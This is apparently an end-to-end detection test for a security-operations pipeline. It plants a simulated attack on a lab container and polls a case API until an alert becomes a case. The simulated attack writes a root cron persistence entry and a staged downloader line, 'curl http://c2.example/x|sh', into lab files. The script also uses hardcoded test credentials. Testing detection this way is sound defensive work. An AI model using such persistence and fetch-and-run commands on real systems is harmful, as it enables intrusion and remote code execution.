"""Real chain: attack on the lab host -> Wazuh alert -> shipper -> NATS -> worker -> case in the API.
Needs deploy/lab and deploy/compose (profiles demo, lab) up. Run from apps/api with uv."""
import subprocess
import time
import uuid

import httpx

tag = uuid.uuid4().hex[:6]
# Atomic T1053.003 style persistence plus a staged downloader, run by hand on the lab host.
cmd = f"echo '* * * * * root /tmp/beacon.sh' > /opt/lab/cron-{tag}; echo 'curl http://c2.example/x|sh' > /opt/lab/stage-{tag}.sh"
def lab_cases(h: dict) -> list:
    r = httpx.get("http://localhost:8000/api/v1/cases", headers=h).json()
    items = r if isinstance(r, list) else r.get("items", r.get("cases", []))
    return [c for c in items if c.get("host") == "lab-host"]


tok0 = httpx.post("http://localhost:8180/realms/secops/protocol/openid-connect/token", data={"grant_type": "password", "client_id": "secops-web", "username": "analyst", "password": "analyst"}).json()["access_token"]
before = {c["id"] for c in lab_cases({"Authorization": f"Bearer {tok0}"})}
subprocess.run(["wsl", "docker", "exec", "secops-lab-lab-host-1", "sh", "-c", cmd], check=True)
tok = httpx.post("http://localhost:8180/realms/secops/protocol/openid-connect/token", data={"grant_type": "password", "client_id": "secops-web", "username": "analyst", "password": "analyst"}).json()["access_token"]
H = {"Authorization": f"Bearer {tok}"}
for _ in range(30):
    new = [c for c in lab_cases(H) if c["id"] not in before]
    if new:
        print("CASE OPENED:", {k: new[0].get(k) for k in ("id", "title", "severity", "status", "host")}, f"({len(new)} new)")
        break
    time.sleep(2)
else:
    raise SystemExit("no new case for the attack within 60 s")
